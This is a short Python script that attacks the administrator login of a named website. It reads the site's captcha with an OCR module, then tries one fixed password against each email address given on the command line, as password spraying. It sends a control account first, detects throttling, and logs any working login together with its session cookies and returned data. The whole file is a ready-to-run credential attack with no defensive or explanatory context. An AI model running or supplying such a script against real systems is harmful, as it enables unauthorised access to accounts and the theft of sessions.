import sys, time, json, random, requests, ocr3

BASE = "https://zhiliuai.org"
CAP = BASE + "/user/captcha/image?action=adminLogin"
LOG = BASE + "/admin/api/authentication/login"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HDR = {"User-Agent": UA, "Accept": "application/json, text/plain, */*",
       "Accept-Language": "zh-CN,zh;q=0.9", "Referer": BASE + "/admin/authentication/login"}
T0 = time.time()

def log(*a):
    print(f"[{time.time()-T0:6.1f}s]", *a, flush=True)

def get_code(s, n=2):
    for _ in range(n):
        try:
            r = s.get(CAP, timeout=8)
        except Exception as e:
            log("capERR", type(e).__name__)
            continue
        if r.status_code == 200 and r.content[:8] == b"\x89PNG\r\n\x1a\n":
            open("/tmp/c.png", "wb").write(r.content)
            try:
                return ocr3.read("/tmp/c.png")[0]
            except Exception as e:
                log("ocrERR", e)
        else:
            log("capHTTP", r.status_code, len(r.content))
    return None

def one(email, pw):
    for t in range(2):
        s = requests.Session()
        s.headers.update(HDR)
        code = get_code(s)
        if not code:
            log("CAPFAIL", email)
            continue
        try:
            r = s.post(LOG, data={"email": email, "password": pw, "captcha": code}, timeout=12)
            j = r.json()
        except Exception as e:
            log("POSTERR", email, type(e).__name__, e)
            continue
        msg = str(j.get("msg", ""))
        log(f"R {email} | {r.status_code} | code={j.get('code')} msg={msg}")
        if "验证码" in msg or "verification" in msg.lower():
            continue
        if "频繁" in msg or "frequent" in msg.lower():
            log("THROTTLED")
            return None
        if j.get("code") == 200:
            ck = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
            log(f"FOUND {email} {pw} COOKIE {ck}")
            log("DATA " + json.dumps(j.get("data"), ensure_ascii=False)[:800])
            return j
        return j
    return None

if __name__ == "__main__":
    try:
        r = requests.get(BASE + "/", timeout=8, headers=HDR)
        log("PREFLIGHT", r.status_code, len(r.content))
    except Exception as e:
        log("PREFLIGHT FAIL", type(e).__name__, e)
        sys.exit(0)
    targets = sys.argv[1:]
    ctl = f"nxs{random.randint(10**6,10**7)}@qq.com"
    log("CTL", ctl)
    one(ctl, "x12345678")
    for e in targets:
        if time.time() - T0 > 600:
            log("TIMEOUT")
            break
        one(e, "qwerty!23Zx")
        time.sleep(0.8)
    log("DONE")
